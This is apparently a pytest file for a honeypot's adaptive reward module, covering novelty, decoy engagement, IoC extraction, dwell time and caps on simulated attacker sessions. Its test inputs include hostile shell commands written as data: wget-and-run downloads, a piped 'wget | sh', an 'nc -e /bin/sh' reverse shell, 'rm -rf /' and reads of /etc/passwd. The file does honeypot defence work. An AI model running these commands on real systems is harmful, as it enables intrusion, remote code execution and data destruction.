"""Phase 12 v2: the outcome-based reward cdp-adaptive-reward-v2 (AC12v2-1, AC12v2-2; D-223, D-265 to D-267, D-319).
Each component on hand-built rows, caps per window and per session, bounds by construction (seeded property test),
failed requests, inconsistencies, windows, replay, the profile-identity scan and cdp-cmdtype-v1 parity."""
import ast
import hashlib
import itertools
import json
import math
import random
import re
from pathlib import Path

import pytest

from ai_core.adaptive import agent as G
from ai_core.adaptive import reward as R
from ai_core.adaptive import tracker as TR
from tests import adaptive_fakes as FK

T0 = 1_700_000_000_000_000
_off = itertools.count()
NO = R.WindowOutcome(profile_changed=False, action_failed=False)
CHANGED = R.WindowOutcome(profile_changed=True, action_failed=False)
FAILED = R.WindowOutcome(profile_changed=False, action_failed=True)
SHA = "ab" * 32
FIXTURE = Path(__file__).resolve().parents[1] / "fixtures/cowrie/phase5_6_sanitized.jsonl"


def ev(kind, t_s=0.0, command=None, **raw):
    eventid = kind if kind.startswith(("cowrie.", "cdp.")) else f"cowrie.{kind}"
    return {"source_event_type": eventid, "timestamp_us": T0 + int(t_s * 1_000_000), "command": command,
            "is_command_input": int(eventid == R.EV_COMMAND), "raw_event": json.dumps({"eventid": eventid, **raw}),
            "file_seq": 1, "byte_offset_start": next(_off)}


def cmd(text, t=0.0):
    return ev("command.input", t, text, input=text)


def dec(kind, t=0.0, **raw):
    return ev(f"cdp.deception.{kind}", t, **raw)


NW = R.DEFAULT_CONFIG.novelty_weight          # frozen 0.8 by D-319; tests below count types and scale by it


def run(events, outcome=NO, state=None, config=R.DEFAULT_CONFIG):
    return R.compute_window_reward(events, outcome, state or R.SessionRewardState.new(T0), config)


# ---- interface, configuration, bounds ------------------------------------------------------------------------------

def test_version_config_and_contract_values():
    assert R.REWARD_VERSION == G.REWARD_VERSION == "cdp-adaptive-reward-v2"          # D-319
    d = R.DEFAULT_CONFIG.to_dict()
    assert d == {"version": "cdp-adaptive-reward-config-v1", "novelty_weight": 0.8, "novelty_cap_window": 3,
                 "novelty_cap_session": 15, "engagement_weight": 2.0, "engagement_cap_window": 2,
                 "engagement_cap_session": 8, "ioc_weight": 1.0, "ioc_cap_window": 2, "ioc_cap_session": 8,
                 "dwell_weight": 0.5, "dwell_window_s": 120.0, "dwell_cap_session_s": 1200.0, "switch_cost": 0.25,
                 "action_failure": 1.0, "inconsistency_weight": 1.0, "inconsistency_cap_window": 2}
    sha = R.DEFAULT_CONFIG.config_sha256()
    assert sha == hashlib.sha256(json.dumps(d, sort_keys=True, separators=(",", ":")).encode()).hexdigest()
    assert R.RewardConfig(ioc_weight=1.5).config_sha256() != sha
    br, _ = run([])
    assert br.version == R.REWARD_VERSION and br.config_sha256 == sha and tuple(br.components) == R.COMPONENTS


@pytest.mark.parametrize("kw", [{"novelty_weight": -1.0}, {"switch_cost": float("nan")}, {"ioc_weight": math.inf},
                                {"novelty_cap_window": 2.0}, {"ioc_cap_session": True}, {"dwell_window_s": 0.5},
                                {"engagement_cap_window": -1}])
def test_config_rejects_invalid_values(kw):
    with pytest.raises(R.RewardError):
        R.RewardConfig(**kw)


def test_bounds_match_the_contract():
    # -3.0: a change and a failure exclude each other, so the contract's -3.25 is a valid but loose bound (D-266);
    # novelty 0.8 (D-319): 0.8*3 + 2*2 + 1*2 + 0.5 = 8.9 per window, 0.8*15 + 16 + 8 + 5 = 41 per session
    assert R.bounds() == {"window_min": -3.0, "window_max": pytest.approx(8.9), "session_max": pytest.approx(41.0)}


def test_inputs_are_validated():
    st = R.SessionRewardState.new(T0)
    with pytest.raises(R.RewardError):
        R.compute_window_reward([], FK.WindowOutcome(False, False), st)   # the double is not this module's type
    with pytest.raises(R.RewardError):
        R.compute_window_reward(["not a row"], NO, st)
    with pytest.raises(R.RewardError):
        R.SessionRewardState.new("0")


# ---- cdp-cmdtype-v1 parity with the v1 reward module (the test may import it; reward.py may not name it) -----------

CORPUS = ["ls -la", "/bin/busybox wget http://x", "cd /tmp; wget http://1.2.3.4/a.sh; chmod +x a.sh; ./a.sh",
          "echo 'aGVsbG8gd29ybGQ=' | base64 -d", "  ", ";;", "uname -a && id", "cat /etc/passwd | grep root",
          "export PATH=/usr/bin:$PATH", "x123", "123", "rm -rf / --no-preserve-root", "enable;system;shell;sh",
          "echo -e '\\x41\\x42'", "über ls", "tftp -g -r x 1.2.3.4", "A=1 B=2 env", "../../bin/sh -c id", "",
          "cat /proc/cpuinfo | grep name | wc -l", "c2V0IC14", "nproc; free -m; lscpu"]


def test_command_types_are_identical_to_the_v1_reward_module():
    from ai_core.rl import intent_reward as v1
    assert R.COMMAND_TYPE_VERSION == v1.COMMAND_TYPE_VERSION
    for c in CORPUS:
        assert R.command_types(c) == v1.command_types(c), c
        for seg in c.split(";"):
            assert R.command_type(seg) == v1.command_type(seg), seg
    for bad in (None, 3, b"ls"):
        with pytest.raises(ValueError):
            v1.command_types(bad)
        with pytest.raises(ValueError):
            R.command_types(bad)


# ---- novelty ----------------------------------------------------------------------------------------------------

def test_novelty_counts_command_types_new_to_the_session():
    br, st = run([cmd("ls"), cmd("ls -la"), cmd("uname -a; id"), cmd("   "),
                  ev("command.failed", 0, "whoami")])    # blank input and non-input rows are no commands
    assert br.components["novelty"] == pytest.approx(3 * NW) and "R-NOVELTY=3" in br.reason_codes
    assert st.command_types == {"ls", "uname", "id"} and st.novelty_used == 3
    br2, _ = run([cmd("id"), cmd("ls /tmp")], state=st)
    assert br2.components["novelty"] == 0.0


def test_novelty_window_cap_marks_the_rest_seen():
    br, st = run([cmd(c) for c in ("ls", "id", "pwd", "w", "uptime")])
    assert br.components["novelty"] == pytest.approx(3 * NW) and "R-NOVELTY-CAP-WINDOW" in br.reason_codes
    br2, _ = run([cmd("w"), cmd("uptime")], state=st)
    assert br2.components["novelty"] == 0.0          # seen in a capped window: never earns later


def test_novelty_session_cap():
    words = iter("".join(p) for p in itertools.product("abcdefgh", repeat=3))
    st, total = R.SessionRewardState.new(T0), 0.0
    for _ in range(7):
        br, st = run([cmd(next(words)) for _ in range(3)], state=st)
        total += br.components["novelty"]
    assert total == pytest.approx(15 * NW) and st.novelty_used == 15 and "R-NOVELTY-CAP-SESSION" in br.reason_codes


# ---- engagement -------------------------------------------------------------------------------------------------

def test_engagement_counts_distinct_event_type_and_target():
    rows = [dec("decoy_access", decoy_id="aws-credentials", operation="read"),
            dec("decoy_access", decoy_id="aws-credentials", operation="copy"),        # same target
            dec("lure_followed", lure_id="L-DB01", host="192.0.2.21", tool="ssh")]
    br, st = run(rows)
    assert br.components["engagement"] == 4.0 and st.engagement_keys == {"decoy_access:aws-credentials",
                                                                          "lure_followed:L-DB01"}
    br2, st2 = run([dec("lure_followed", lure_id="L-NAS", host="192.0.2.35", tool="ssh"),
                    dec("exec_simulated", path="/tmp/x", source_url="http://a.example.com/x"),
                    dec("decoy_access", decoy_id="ssh-id-rsa", operation="read")], state=st)
    assert br2.components["engagement"] == 4.0 and "R-ENGAGEMENT-CAP-WINDOW" in br2.reason_codes
    br3, _ = run([dec("decoy_access", decoy_id="ssh-id-rsa", operation="read")], state=st2)
    assert br3.components["engagement"] == 0.0       # seen in the capped window


def test_other_deception_events_are_not_engagement():
    rows = [dec(k) for k in ("pkg_simulated", "net_blocked", "friction", "template_served", "delay_applied",
                             "profile_applied")]
    assert run(rows)[0].components["engagement"] == 0.0
    # v2 (D-319): a simulated download is the honeypot's answer to the attacker's own command, not engagement
    br, st = run([dec("download_simulated", url="http://a.example.com/x", host="a.example.com", path="/tmp/x")])
    assert br.components["engagement"] == 0.0 and st.engagement_keys == frozenset()


def test_engagement_session_cap():
    st, total = R.SessionRewardState.new(T0), 0.0
    for i in range(6):
        br, st = run([dec("decoy_access", decoy_id=f"d{i}-{j}") for j in range(2)], state=st)
        total += br.components["engagement"]
    assert total == 16.0 and st.engagement_used == 8 and "R-ENGAGEMENT-CAP-SESSION" in br.reason_codes


# ---- ioc ----------------------------------------------------------------------------------------------------------

@pytest.mark.parametrize("command,expected", [
    ("wget http://Evil.Example.com/a.sh", {"url:http://evil.example.com/a.sh", "host:evil.example.com"}),
    ("curl -s -o /tmp/x --url https://user:pw@1.2.3.4:443/p?q=1#frag", {"url:https://1.2.3.4/p?q=1", "host:1.2.3.4"}),
    ("wget -O x.sh 5.6.7.8/b", {"url:http://5.6.7.8/b", "host:5.6.7.8"}),
    ("cd /tmp && busybox wget -qO- http://h.example.net:8080/x | sh",
     {"url:http://h.example.net:8080/x", "host:h.example.net"}),
    ("sudo /usr/bin/wget http://a.example.org/z", {"url:http://a.example.org/z", "host:a.example.org"}),
    ('wget "http://q.example.com/a?b=1&c=2" 2>&1 > /dev/null', {"url:http://q.example.com/a?b=1&c=2",
                                                                "host:q.example.com"}),
    ("nc -e /bin/sh 9.9.9.9 4444", {"host:9.9.9.9"}),
    ("tftp -g -r bins.sh 7.7.7.7", {"host:7.7.7.7"}),
    ("ftpget -u a -p b 6.6.6.6 local remote", {"host:6.6.6.6"}),
    ("nc -lvp 4444", set()), ("nc -l 4444", set()), ("echo http://x.example.com", set()), ("wget", set()),
    # the deception address space (D-237) is never an IoC: lure contacts count under engagement only
    ("wget http://192.0.2.21/x", set()), ("curl backup.corp.internal/db", set()), ("nc 198.51.100.10 22", set()),
    ("wget 203.0.113.5/a", set()),
])
def test_network_iocs(command, expected):
    assert set(R.network_iocs(command)) == expected


def test_ioc_reward_window_and_session_caps():
    br, st = run([cmd("wget http://a.example.com/1"), cmd("wget http://a.example.com/2")])
    assert br.components["ioc"] == 2.0 and "R-IOC-CAP-WINDOW" in br.reason_codes     # 3 new, 2 credited
    assert {"url:http://a.example.com/1", "url:http://a.example.com/2", "host:a.example.com"} == st.iocs
    st, total = R.SessionRewardState.new(T0), 0.0
    for i in range(6):
        br, st = run([cmd(f"nc 10.0.{i}.1 80"), cmd(f"nc 10.0.{i}.2 80")], state=st)
        total += br.components["ioc"]
    assert total == 8.0 and "R-IOC-CAP-SESSION" in br.reason_codes


def test_upload_hashes_are_iocs():
    br, st = run([ev("session.file_upload", 0, shasum=SHA.upper()), ev("session.file_upload", 0, shasum="nothex"),
                  ev("session.file_upload", 0)])
    assert br.components["ioc"] == 1.0 and st.iocs == {f"sha256:{SHA}"}


def test_iocs_come_from_the_command_in_any_mode():
    # the same attacker command earns the same IoCs whichever mode answered it (deny carries host=None)
    c = cmd("wget http://m.example.com/p.sh")
    deny = run([c, dec("net_blocked", tool="wget", mode="deny", host=None)])[0]
    offline = run([c, dec("net_blocked", tool="wget", mode="offline", host="m.example.com")])[0]
    simulate = run([c, dec("download_simulated", url="http://m.example.com/p.sh", host="m.example.com")])[0]
    assert deny.components["ioc"] == offline.components["ioc"] == simulate.components["ioc"] == 2.0


def test_lure_contact_counts_as_engagement_only():
    br, _ = run([cmd("nc 192.0.2.21 3306"), dec("lure_followed", lure_id="L-DB01", host="192.0.2.21", tool="nc"),
                 dec("net_blocked", tool="nc", mode="offline", host="192.0.2.21")])
    assert br.components["engagement"] == 2.0 and br.components["ioc"] == 0.0


def test_no_attacker_text_in_reason_codes_and_no_userinfo_kept():
    br, st = run([cmd("curl http://admin:hunter2@x.example.com/secret")])
    assert not any("example" in code or "hunter2" in code for code in br.reason_codes)
    assert not any("hunter2" in i or "admin" in i for i in st.iocs)


# ---- dwell --------------------------------------------------------------------------------------------------------

def test_dwell_is_the_event_time_increase_capped_per_window():
    br, st = run([cmd("ls", 30), cmd("id", 60)])
    assert br.components["dwell"] == 0.25 and st.last_activity_us == T0 + 60_000_000
    br2, st2 = run([cmd("pwd", 400)], state=st)
    assert br2.components["dwell"] == 0.5 and "R-DWELL-CAP-WINDOW" in br2.reason_codes
    br3, st3 = run([cmd("w", 100)], state=st2)        # a late row adds no duration
    assert br3.components["dwell"] == 0.0 and st3.last_activity_us == st2.last_activity_us
    br4, st4 = run([], state=st3)
    assert br4.components["dwell"] == 0.0 and st4 == st3


def test_dwell_session_cap():
    st, total = R.SessionRewardState.new(T0), 0.0
    for i in range(1, 15):
        br, st = run([cmd("ls", 120 * i)], state=st)
        total += br.components["dwell"]
    assert total == 5.0 and st.dwell_used_us == 1_200_000_000 and "R-DWELL-CAP-SESSION" in br.reason_codes


# ---- switch cost, action failure, inconsistency ------------------------------------------------------------------

def test_switch_cost_and_action_failure():
    assert run([], CHANGED)[0].components == {**run([])[0].components, "switch_cost": -0.25}
    failed = run([], FAILED)[0]
    assert failed.components["action_failure"] == -1.0 and failed.components["switch_cost"] == 0.0
    assert "R-ACTION_FAILURE=1" in failed.reason_codes and "R-SWITCH_COST=0" in failed.reason_codes
    with pytest.raises(R.RewardError):
        R.WindowOutcome(profile_changed=True, action_failed=True)
    with pytest.raises(R.RewardError):
        R.WindowOutcome(profile_changed=1, action_failed=False)


def test_inconsistency_is_penalized_and_capped():
    assert run([dec("inconsistency", command_class="ps")])[0].components["inconsistency"] == -1.0
    br = run([dec("inconsistency", command_class=c) for c in ("ps", "ls", "w")])[0]
    assert br.components["inconsistency"] == -2.0 and "R-INCONSISTENCY-CAP-WINDOW" in br.reason_codes


def test_every_component_has_a_reason_code():
    br, _ = run([cmd("wget http://z.example.com/a", 10), dec("decoy_access", decoy_id="d"), dec("inconsistency")],
                FAILED)
    for name in R.COMPONENTS:
        assert any(code.startswith(f"R-{name.upper()}=") for code in br.reason_codes), name
    assert br.total == math.fsum(br.components.values())


# ---- state ---------------------------------------------------------------------------------------------------------

def test_state_round_trips_through_json_and_rejects_malformed_input():
    _, st = run([cmd("wget http://a.example.com/x", 5), dec("decoy_access", decoy_id="d1")])
    d = json.loads(json.dumps(st.to_dict()))
    assert R.SessionRewardState.from_dict(d) == st
    for bad in ({**d, "extra": 1}, {k: v for k, v in d.items() if k != "iocs"}, {**d, "novelty_used": -1},
                {**d, "iocs": "x"}, {**d, "command_types": [1]}, {**d, "last_activity_us": 1.5}):
        with pytest.raises(R.RewardError):
            R.SessionRewardState.from_dict(bad)


def test_history_is_seen_but_earns_nothing():
    hist = [ev("session.connect", 0), ev("login.success", 90), cmd("uname -a; wget http://h.example.com/a", 91),
            ev("session.file_upload", 91, shasum=SHA)]
    st = R.SessionRewardState.new(T0, history=hist)
    assert st.last_activity_us == T0 + 91_000_000 and st.novelty_used == st.ioc_used == st.dwell_used_us == 0
    br, _ = run([cmd("uname", 101), cmd("wget http://h.example.com/a", 101)], state=st)
    assert br.components["novelty"] == br.components["ioc"] == 0.0 and br.components["dwell"] == 0.5 * 10 / 120


# ---- the tracker with the real reward: windows, executed outcome, replay -------------------------------------------

def _tracker(action=3):
    tr = TR.TransitionTracker(G.AdaptiveAgent(G.AgentConfig(epsilon_start=0.0, epsilon_floor=0.0)), mode="act-learn")
    for s in range(540):
        tr.agent.q[s], tr.agent.n[s] = [0.0] * 9, [0] * 9
        tr.agent.q[s][action] = 1.0
    return tr


def test_tracker_uses_this_module_by_default():
    assert _tracker().reward is R


@pytest.mark.parametrize("status,switch,failure", [("applied", -0.25, 0.0), ("rejected", 0.0, -1.0),
                                                   ("failed", 0.0, -1.0), ("expired", 0.0, -1.0), (None, 0.0, -1.0)])
def test_rejected_failed_and_expired_requests_pay_the_failure_and_no_switch_cost(status, switch, failure):
    tr, rows = _tracker(), [ev("session.connect", 0), ev("login.success", 1)]
    d = tr.step("s1", rows, health=FK.HEALTH_NO_LIMIT).decision
    if status:
        tr.record_result("s1", d["decision_id"], status)
    u = tr.step("s1", rows + [cmd("ls", 2)], health=FK.HEALTH_NO_LIMIT).update
    assert u["reward_components"]["switch_cost"] == switch and u["reward_components"]["action_failure"] == failure
    assert u["reward_version"] == R.REWARD_VERSION and u["reward_config_sha256"] == R.DEFAULT_CONFIG.config_sha256()


def test_rows_outside_the_window_are_ignored():
    tr, h = _tracker(action=0), FK.HEALTH_NO_LIMIT
    rows = [ev("session.connect", 0), ev("login.success", 1)]
    tr.step("s1", rows, health=h)
    rows += [cmd("uname -a; wget http://o.example.com/x", 2)]
    u1 = tr.step("s1", rows, health=h).update
    assert u1["reward_components"]["novelty"] == pytest.approx(2 * NW) and u1["reward_components"]["ioc"] == 2.0
    rows += [cmd("uname", 3), cmd("wget http://o.example.com/x", 3), cmd("id", 3)]
    u2 = tr.step("s1", rows, health=h).update
    assert u2["reward_components"]["novelty"] == pytest.approx(NW) and u2["reward_components"]["ioc"] == 0.0   # `id`
    assert u2["window_events"] == 3
    rows += [cmd("pwd", 4)]
    u3 = tr.step("s1", rows, health=h).update
    assert u3["reward_components"]["novelty"] == pytest.approx(NW) and u3["window_events"] == 1  # not recounted
    assert u3["reward_components"]["dwell"] == 0.5 * 1 / 120


def test_the_tracker_passes_the_opening_batch_as_history():   # D-267
    tr, h = _tracker(action=0), FK.HEALTH_NO_LIMIT
    rows = [ev("session.connect", 0), ev("login.success", 1), cmd("uname -a; wget http://o.example.com/x", 1)]
    tr.step("s1", rows, health=h)                                # the opening batch holds commands
    rows += [cmd("uname", 2), cmd("wget http://o.example.com/x", 2), cmd("id", 3)]
    u = tr.step("s1", rows, health=h).update
    assert u["reward_components"]["novelty"] == pytest.approx(NW) and u["reward_components"]["ioc"] == 0.0  # `id`
    assert u["reward_components"]["dwell"] == 0.5 * 2 / 120     # from the opening batch's last row, not the connect


def test_replay_gives_identical_values(tmp_path):
    rows = [cmd("ls", 1), cmd("wget http://r.example.com/a", 5), dec("decoy_access", 6, decoy_id="d"),
            dec("inconsistency", 7)]
    a = run(rows, CHANGED)
    b = run([dict(r) for r in rows], CHANGED)
    assert a == b and json.dumps(a[1].to_dict()) == json.dumps(b[1].to_dict())
    runs = []
    for i in range(2):
        tr = TR.TransitionTracker(G.AdaptiveAgent(G.AgentConfig(seed=7)), mode="act-learn")
        decisions, updates = FK.replay(FIXTURE, tmp_path / f"r{i}.db", tr, controller=FK.ScriptedController())
        runs.append((decisions, updates))
    assert runs[0] == runs[1] and runs[0][1]
    assert all(u["reward_version"] == R.REWARD_VERSION and set(u["reward_components"]) == set(R.COMPONENTS)
               for u in runs[0][1])


# ---- bounds by construction: seeded property test ------------------------------------------------------------------

WORDS = ["".join(p) for p in itertools.product("abcdef", repeat=2)]


def _random_row(rng, t):
    k = rng.randrange(9)
    if k <= 2:
        text = rng.choice([" ".join(rng.choices(WORDS, k=rng.randint(1, 3))),
                           f"wget http://h{rng.randrange(30)}.example.com/{rng.randrange(5)}",
                           f"nc 10.0.0.{rng.randrange(40)} 80", "   ", "; ;"])
        row = cmd(text, t)
    elif k == 3:
        row = dec(rng.choice(list(R.ENGAGEMENT_TARGET)).rsplit(".", 1)[1], t,
                  decoy_id=f"d{rng.randrange(12)}", lure_id=f"L{rng.randrange(5)}", url=f"u{rng.randrange(9)}",
                  path=f"/tmp/{rng.randrange(6)}")
    elif k == 4:
        row = ev("session.file_upload", t, shasum=f"{rng.randrange(16 ** 6):064x}")
    elif k == 5:
        row = dec("inconsistency", t)
    elif k == 6:
        row = dec("net_blocked", t, mode="deny", host=None)
    else:
        row = ev(rng.choice(["session.connect", "command.failed", "client.size", "log.closed"]), t)
    if rng.random() < 0.05:
        row["timestamp_us"] = None
    return row


def test_bounds_hold_by_construction_over_random_sequences():
    rng = random.Random(20261122)
    configs = [R.DEFAULT_CONFIG] + [R.RewardConfig(
        novelty_weight=rng.uniform(0, 3), novelty_cap_window=rng.randint(0, 5), novelty_cap_session=rng.randint(0, 20),
        engagement_weight=rng.uniform(0, 3), engagement_cap_window=rng.randint(0, 4),
        engagement_cap_session=rng.randint(0, 10), ioc_weight=rng.uniform(0, 3), ioc_cap_window=rng.randint(0, 4),
        ioc_cap_session=rng.randint(0, 10), dwell_weight=rng.uniform(0, 2), dwell_window_s=rng.uniform(1, 300),
        dwell_cap_session_s=rng.uniform(0, 2000), switch_cost=rng.uniform(0, 1), action_failure=rng.uniform(0, 2),
        inconsistency_weight=rng.uniform(0, 2), inconsistency_cap_window=rng.randint(0, 4)) for _ in range(5)]
    eps, windows = 1e-9, 0
    for config in configs:
        b = R.bounds(config)
        for _ in range(60):
            st, t, positive = R.SessionRewardState.new(T0), 0.0, 0.0
            for _ in range(rng.randint(1, 30)):
                rows = []
                for _ in range(rng.randint(0, 25)):
                    t += rng.choice([0, 0.2, 1, 30, 150, -40])
                    rows.append(_random_row(rng, t))
                br, st = R.compute_window_reward(rows, rng.choice([NO, CHANGED, FAILED]), st, config)
                windows += 1
                assert b["window_min"] - eps <= br.total <= b["window_max"] + eps
                assert br.total == math.fsum(br.components.values()) and tuple(br.components) == R.COMPONENTS
                assert all(any(c.startswith(f"R-{n.upper()}=") for c in br.reason_codes) for n in R.COMPONENTS)
                positive = math.fsum([positive, *(v for v in br.components.values() if v > 0)])
                assert positive <= b["session_max"] + eps
                assert st.novelty_used <= config.novelty_cap_session and st.ioc_used <= config.ioc_cap_session
                assert st.engagement_used <= config.engagement_cap_session
                assert st.dwell_used_us <= config.dwell_us()[1]
                assert R.SessionRewardState.from_dict(json.loads(json.dumps(st.to_dict()))) == st
    assert windows > 3000


# ---- static scan: profile identity only in the switch and failure terms --------------------------------------------

PROFILE_RE = re.compile(r"profile|SAFE_BASELINE", re.I)
ALLOWED_SCOPES = {"WindowOutcome", "_action_terms"}


def profile_mentions(source):
    """(line, text) of every identifier, attribute, import alias, keyword or non-docstring string that names profile
    identity outside the allowed scopes."""
    tree = ast.parse(source)
    docstrings = {id(n.body[0].value) for n in ast.walk(tree)
                  if isinstance(n, (ast.Module, ast.ClassDef, ast.FunctionDef)) and n.body
                  and isinstance(n.body[0], ast.Expr) and isinstance(n.body[0].value, ast.Constant)}
    hits = []

    def visit(node):
        if isinstance(node, (ast.ClassDef, ast.FunctionDef)) and node.name in ALLOWED_SCOPES:
            return
        texts = [getattr(node, a, None) for a in ("id", "attr", "arg", "name", "asname", "module")]
        if isinstance(node, ast.Constant) and isinstance(node.value, str) and id(node) not in docstrings:
            texts.append(node.value)
        hits.extend((getattr(node, "lineno", 0), t) for t in texts if isinstance(t, str) and PROFILE_RE.search(t))
        for child in ast.iter_child_nodes(node):
            visit(child)

    visit(tree)
    return hits


def test_profile_identity_appears_only_in_the_switch_and_failure_terms():
    source = Path(R.__file__).read_text()
    assert profile_mentions(source) == []
    defined = {n.name for n in ast.walk(ast.parse(source)) if isinstance(n, (ast.ClassDef, ast.FunctionDef))}
    assert ALLOWED_SCOPES <= defined
    # the scan does catch a profile read, a profile import and a profile-keyed lookup
    assert profile_mentions("x = row['profile']\nfrom .actions import PROFILE_FAMILY\ny = s.active_profile\n")
    assert profile_mentions("if p == 'SAFE_BASELINE':\n    pass\n")
